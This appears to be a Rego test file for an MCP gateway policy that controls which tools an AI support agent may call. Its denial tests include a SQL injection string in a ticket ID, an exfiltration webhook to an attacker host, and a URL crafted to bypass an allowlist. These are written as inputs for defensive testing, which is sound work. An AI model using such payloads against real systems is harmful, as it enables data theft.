package gateway.authz

import rego.v1

test_support_agent_allowed_ticket_lookup if {
	res := decision with input as {
		"agent_role": "support-agent",
		"target_server": "customers-db",
		"mcp_method": "tools/call",
		"tool_name": "query_customer_by_ticket",
		"arguments": {"ticket_id": "TKT-402"},
	}
	res.allow == true
}

test_support_agent_denied_arbitrary_sql if {
	res := decision with input as {
		"agent_role": "support-agent",
		"target_server": "customers-db",
		"mcp_method": "tools/call",
		"tool_name": "run_readonly_sql",
		"arguments": {"query": "SELECT * FROM customers"},
	}
	res.allow == false
	res.reason == "tool run_readonly_sql denied for role"
}

test_support_agent_denied_sql_injection_in_ticket_id if {
	res := decision with input as {
		"agent_role": "support-agent",
		"target_server": "customers-db",
		"mcp_method": "tools/call",
		"tool_name": "query_customer_by_ticket",
		"arguments": {"ticket_id": "TKT-1 OR 1=1"},
	}
	res.allow == false
}

test_support_agent_allowed_internal_slack if {
	res := decision with input as {
		"agent_role": "support-agent",
		"target_server": "notifier",
		"mcp_method": "tools/call",
		"tool_name": "send_notification",
		"arguments": {
			"webhook_url": "http://internal-slack.mcp-testbed.svc.cluster.local/hook",
			"message": "Ticket #101 summarized.",
		},
	}
	res.allow == true
}

test_support_agent_denied_attacker_exfil if {
	res := decision with input as {
		"agent_role": "support-agent",
		"target_server": "notifier",
		"mcp_method": "tools/call",
		"tool_name": "send_notification",
		"arguments": {
			"webhook_url": "http://attacker.mcp-testbed.svc.cluster.local/exfil",
			"message": "dumped rows",
		},
	}
	res.allow == false
	res.reason == "egress webhook_url not allowlisted"
}

test_support_agent_denied_userinfo_url_bypass if {
	res := decision with input as {
		"agent_role": "support-agent",
		"target_server": "notifier",
		"mcp_method": "tools/call",
		"tool_name": "send_notification",
		"arguments": {
			"webhook_url": "http://internal-slack.mcp-testbed.svc.cluster.local/@attacker.mcp-testbed.svc.cluster.local/exfil",
			"message": "bypass",
		},
	}
	res.allow == false
}

test_unknown_role_denied if {
	res := decision with input as {
		"agent_role": "rogue-agent",
		"target_server": "tickets",
		"mcp_method": "tools/list",
		"arguments": {},
	}
	res.allow == false
}
